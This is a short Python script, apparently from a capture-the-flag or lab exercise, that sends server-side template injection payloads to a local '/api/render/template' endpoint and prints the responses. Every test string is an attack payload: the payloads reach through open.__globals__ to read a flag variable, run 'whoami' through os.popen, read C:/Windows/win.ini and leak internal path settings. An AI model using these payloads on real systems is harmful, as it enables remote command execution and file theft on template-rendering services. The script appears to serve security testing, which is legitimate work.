import json, urllib.request

BASE = "http://127.0.0.1:8890"

def post(payload):
    data = json.dumps({"template": payload}).encode()
    r = urllib.request.Request(BASE + "/api/render/template", data=data,
                               headers={"Content-Type": "application/json"}, method="POST")
    try:
        with urllib.request.urlopen(r, timeout=10) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

tests = [
    "{{ open.__globals__['SSTI_FLAG'] }}",
    "{{ open.__globals__['os'].popen('whoami').read() }}",
    "{{ open.__globals__['_read_text']('C:/Windows/win.ini')[:80] }}",
    "{{ open.__globals__['FILES_ROOT'] }}",
    "{{ open.__globals__['_HERE'] }}",
    "{{ str(open) }}",
]
for t in tests:
    print(repr(t))
    print("   ->", post(t))
